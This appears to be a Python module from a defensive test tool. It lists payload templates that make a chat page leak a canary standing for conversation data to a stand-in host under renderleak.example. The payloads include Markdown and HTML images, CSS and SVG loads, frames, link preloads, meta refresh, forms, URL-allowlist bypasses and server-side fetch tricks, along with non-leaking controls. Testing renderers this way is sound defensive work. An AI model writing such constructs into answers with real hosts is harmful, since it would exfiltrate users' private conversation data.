"""The test patterns.

Every pattern is a piece of text a model could write. None of them contains script.
Each one gets its own host name under ``renderleak.example`` (``.example`` is reserved by
RFC 2606 and never belongs to anyone) and its own canary, a fixed random-looking string that
stands in for conversation data. When a request leaves the page, the host name says which
pattern caused it.

Placeholders in the templates:
  {U} full target address        {H} target host         {P} path and query with the canary
  {C} canary                     {A} a host the app allows {S} loopback address of the local sink
"""

from __future__ import annotations

import hashlib
from dataclasses import dataclass

BASE_HOST = "renderleak.example"
DEFAULT_ALLOWED = "allowed.example"

# What triggers the request.
AUTO, CLICK = "auto", "click"
# What kind of evidence counts for the pattern.
REQUEST, HINT, SERVER, CONTROL = "request", "hint", "server", "control"


@dataclass(frozen=True)
class Pattern:
    id: str
    family: str
    text: str
    fix: str
    trigger: str = AUTO
    kind: str = REQUEST
    note: str = ""

    @property
    def canary(self) -> str:
        return "rl" + hashlib.sha256(self.id.encode()).hexdigest()[:10]

    @property
    def host(self) -> str:
        return f"{self.id}.{BASE_HOST}"

    @property
    def marker(self) -> str:
        """Plain text placed in front of the pattern, so we can see that the answer was shown."""
        return f"rl-{self.id}-ok"

    def render(self, allowed: str = DEFAULT_ALLOWED, sink: str = "http://127.0.0.1:9", scheme: str = "https") -> str:
        path = f"/a.png?d={self.canary}"
        body = self.text
        for key, value in (
            ("{U}", f"{scheme}://{self.host}{path}"),
            ("{H}", self.host),
            ("{P}", path),
            ("{C}", self.canary),
            ("{A}", allowed),
            ("{S}", f"{sink}/s/{self.id}/a.png?d={self.canary}"),
            ("{X}", scheme),
        ):
            body = body.replace(key, value)
        return f"{self.marker}\n\n{body}\n"


def _p(id, family, text, fix, **kw) -> Pattern:
    return Pattern(id, family, text, fix, **kw)


_MD = "markdown-image"
_HTML = "html-media"
_CSS = "css"
_SVG = "svg"
_FRAME = "frame"
_LINK = "link-tag"
_NAV = "navigation"
_FORM = "form"
_A = "link"
_ALLOW = "allowlist-bypass"
_SERVER = "server-fetch"
_EMB = "embedded-language"
_CTL = "control"

LEAKS: tuple[Pattern, ...] = (
    # Markdown images: raw HTML can be off and these still work.
    _p("md-image", _MD, "![chart]({U})", "image"),
    _p("md-image-title", _MD, '![chart]({U} "Monthly chart")', "image"),
    _p("md-image-angle", _MD, "![chart](<{U}>)", "image"),
    _p("md-image-reference", _MD, "![chart][c1]\n\n[c1]: {U}", "image", note="The address sits in a separate line."),
    _p("md-image-linked", _MD, "[![chart]({U})](#more)", "image"),
    _p("md-image-in-table", _MD, "| Month | Chart |\n| --- | --- |\n| May | ![chart]({U}) |", "image"),
    _p("md-image-no-scheme", _MD, "![chart](//{H}{P})", "image", note="Starts with // instead of https://."),
    _p("md-image-uppercase", _MD, "![chart](HTTPS://{H}{P})", "image"),
    _p("md-image-entity", _MD, "![chart](https&#58;//{H}{P})", "image", note="The colon is written as an HTML entity."),
    _p("md-image-data-in-host", _MD, "![chart](https://{C}.{H}/a.png)", "image",
       note="The data is in the host name, there is no query string to strip."),
    # HTML media tags.
    _p("img-src", _HTML, '<img src="{U}" alt="">', "image"),
    _p("img-hidden", _HTML, '<img src="{U}" alt="" width="1" height="1" style="opacity:0">', "image",
       note="Nothing to see on screen."),
    _p("img-srcset", _HTML, '<img srcset="{U} 1x" alt="">', "image"),
    _p("img-lazy", _HTML, '<img loading="lazy" src="{U}" alt="" width="20" height="20">', "image"),
    _p("img-full-referrer", _HTML, '<img referrerpolicy="unsafe-url" src="{U}" alt="">', "image",
       note="Also sends the full address of the chat page in the Referer header."),
    _p("picture-source", _HTML, '<picture><source srcset="{U}"><img alt=""></picture>', "image"),
    _p("input-image", _HTML, '<input type="image" src="{U}" alt="">', "image"),
    _p("table-background", _HTML, '<table background="{U}"><tr><td>May</td></tr></table>', "image"),
    _p("video-poster", _HTML, '<video poster="{U}"></video>', "image"),
    _p("video-src", _HTML, '<video src="{U}" preload="auto"></video>', "media"),
    _p("audio-src", _HTML, '<audio src="{U}" preload="auto"></audio>', "media"),
    # CSS, inline or in a style block.
    _p("css-inline-background", _CSS, '<div style="background:url({U})">May</div>', "style"),
    _p("css-block-background", _CSS, "<style>.rl1{background:url({U})}</style><div class=\"rl1\">May</div>", "style"),
    _p("css-import", _CSS, '<style>@import "{U}";</style>', "stylesheet"),
    _p("css-font", _CSS, "<style>@font-face{font-family:rl2;src:url({U})}.rl2{font-family:rl2}</style><p class=\"rl2\">May</p>",
       "font"),
    _p("css-image-set", _CSS, "<div style=\"background-image:image-set('{U}' 1x)\">May</div>", "style"),
    _p("css-list-marker", _CSS, '<ul style="list-style-image:url({U})"><li>May</li></ul>', "style"),
    _p("css-content", _CSS, "<style>.rl3::before{content:url({U})}</style><p class=\"rl3\">May</p>", "style"),
    _p("css-border-image", _CSS, '<div style="border:2px solid;border-image:url({U}) 1">May</div>', "style"),
    _p("css-mask", _CSS, '<div style="mask-image:url({U})">May</div>', "style"),
    # SVG written straight into the answer.
    _p("svg-image", _SVG, '<svg width="20" height="20"><image href="{U}" width="20" height="20"/></svg>', "svg"),
    _p("svg-filter-image", _SVG,
       '<svg width="20" height="20"><filter id="rlf"><feImage href="{U}"/></filter><rect width="20" height="20" filter="url(#rlf)"/></svg>',
       "svg"),
    _p("svg-style", _SVG, '<svg width="20" height="20"><style>.rl4{background:url({U})}</style></svg><div class="rl4">May</div>', "svg"),
    # Frames and plugins.
    _p("iframe-src", _FRAME, '<iframe src="{U}" width="20" height="20"></iframe>', "frame"),
    _p("iframe-srcdoc", _FRAME, "<iframe srcdoc=\"&lt;img src='{U}'&gt;\" width=\"20\" height=\"20\"></iframe>", "srcdoc"),
    _p("iframe-data", _FRAME, '<iframe src="data:text/html,%3Cimg%20src=%22{U}%22%3E" width="20" height="20"></iframe>', "frame"),
    _p("object-data", _FRAME, '<object data="{U}" width="20" height="20"></object>', "object"),
    _p("embed-src", _FRAME, '<embed src="{U}" width="20" height="20">', "object"),
    # <link> tags.
    _p("link-stylesheet", _LINK, '<link rel="stylesheet" href="{U}">', "linktag"),
    _p("link-preload", _LINK, '<link rel="preload" as="image" href="{U}">', "linktag"),
    _p("link-prefetch", _LINK, '<link rel="prefetch" href="{U}">', "linktag"),
    _p("link-modulepreload", _LINK, '<link rel="modulepreload" href="{U}">', "linktag"),
    _p("link-preconnect", _LINK, '<link rel="preconnect" href="https://{C}.{H}">', "hint", kind=HINT,
       note="Opens a connection only. The data is in the host name."),
    _p("link-dns-prefetch", _LINK, '<link rel="dns-prefetch" href="//{C}.{H}">', "hint", kind=HINT,
       note="Asks DNS only. The data is in the host name."),
    # The page itself moves, or its base address changes.
    _p("meta-refresh", _NAV, '<meta http-equiv="refresh" content="0;url={U}">', "navigation",
       note="The whole page leaves. No Content-Security-Policy directive covers it."),
    _p("base-href", _NAV, '<base href="{X}://{H}/"><img src="a.png?d={C}" alt="">', "base",
       note="Every relative address on the page now points to the new host."),
    # Forms: need a press of a button.
    _p("form-action", _FORM, '<form action="{U}" method="get"><input type="hidden" name="d" value="{C}"><button>Continue</button></form>',
       "form", trigger=CLICK),
    _p("form-button", _FORM, '<form><input type="hidden" name="d" value="{C}"><button formaction="{U}">Continue</button></form>',
       "form", trigger=CLICK),
    # Links: need a click.
    _p("md-link", _A, "[Open the report]({U})", "link", trigger=CLICK),
    _p("md-link-reference", _A, "[Open the report][r1]\n\n[r1]: {U}", "link", trigger=CLICK),
    _p("md-autolink", _A, "<{U}>", "link", trigger=CLICK),
    _p("md-bare-address", _A, "Report: {U}", "link", trigger=CLICK),
    _p("html-link-ping", _A, '<a href="#more" ping="{U}">Open the report</a>', "ping", trigger=CLICK,
       note="The visible link is harmless, the ping goes elsewhere."),
    _p("svg-link", _A, '<svg width="120" height="20"><a href="{U}"><text y="15">Open the report</text></a></svg>', "link",
       trigger=CLICK),
    # Allowlists that compare text instead of parsing the address.
    _p("allow-userinfo", _ALLOW, "[Open the report](https://{A}@{H}{P})", "link", trigger=CLICK,
       note="The allowed name is only a user name here. As an image the browser refuses this form."),
    _p("allow-as-subdomain", _ALLOW, "![chart](https://{A}.{H}{P})", "allowlist"),
    _p("allow-in-path", _ALLOW, "![chart](https://{H}/{A}{P})", "allowlist"),
    _p("allow-in-query", _ALLOW, "![chart](https://{H}{P}&from=https://{A}/)", "allowlist"),
    _p("allow-backslash", _ALLOW, "![chart](https://{H}\\\\@{A}{P})", "allowlist",
       note="Browsers read the backslash as a slash, many server-side parsers do not."),
    _p("allow-redirect", _ALLOW, "![chart]({X}://{A}/renderleak-redirect?to={U})", "redirect",
       note="The allowed host answers with a redirect to another host."),
    # The page asks its own server, the server fetches.
    _p("server-link-preview", _SERVER, "Report: {S}", "preview", kind=SERVER,
       note="Seen in the local sink, not in the browser."),
    _p("server-image-proxy", _SERVER, "![chart]({S})", "proxy", kind=SERVER,
       note="Seen in the local sink, not in the browser."),
    # Languages inside Markdown.
    _p("diagram-label", _EMB, "```mermaid\ngraph TD\n  A[\"<img src='{U}'>\"]\n```", "embedded"),
    _p("math-graphics", _EMB, "$$\\includegraphics{{U}}$$", "embedded"),
)

CONTROLS: tuple[Pattern, ...] = tuple(
    Pattern(id, _CTL, text, "none", kind=CONTROL, note=note)
    for id, text, note in (
        ("ctl-plain-text", "Sales rose in May.", "No address at all."),
        ("ctl-code-block", "```\n![chart]({U})\n```", "Shown as code."),
        ("ctl-inline-code", "Write `![chart]({U})` to add a chart.", "Shown as code."),
        ("ctl-data-image", "![dot](data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==)", "The image is inside the text."),
        ("ctl-own-image", "![logo](/renderleak-own.png)", "Comes from the page's own server."),
        ("ctl-allowed-image", "![logo](https://{A}/logo.png)", "Comes from the host you allow."),
        ("ctl-svg-inside-data-image",
         "<img alt=\"\" src=\"data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg'%3E%3Cimage href='{U}'/%3E%3C/svg%3E\">",
         "A text scanner sees an address, the browser does not load it."),
        ("ctl-svg-use-remote", '<svg width="20" height="20"><use href="{U}#a"/></svg>', "The browser refuses remote <use>."),
        ("ctl-comment", '<!-- <img src="{U}"> -->', "HTML comment."),
        ("ctl-template", '<template><img src="{U}"></template>', "Never drawn, never loaded."),
    )
)

ALL: tuple[Pattern, ...] = LEAKS + CONTROLS
BY_ID = {p.id: p for p in ALL}
assert len(BY_ID) == len(ALL)


def select(spec: str | None, controls: bool = True) -> list[Pattern]:
    """Pick patterns by id or family, comma separated. None means all of them."""
    if not spec:
        return [p for p in ALL if controls or p.kind != CONTROL]
    wanted = [s.strip() for s in spec.split(",") if s.strip()]
    unknown = [w for w in wanted if w not in BY_ID and all(p.family != w for p in ALL)]
    if unknown:
        raise ValueError("unknown pattern or family: " + ", ".join(unknown))
    return [p for p in ALL if p.id in wanted or p.family in wanted]
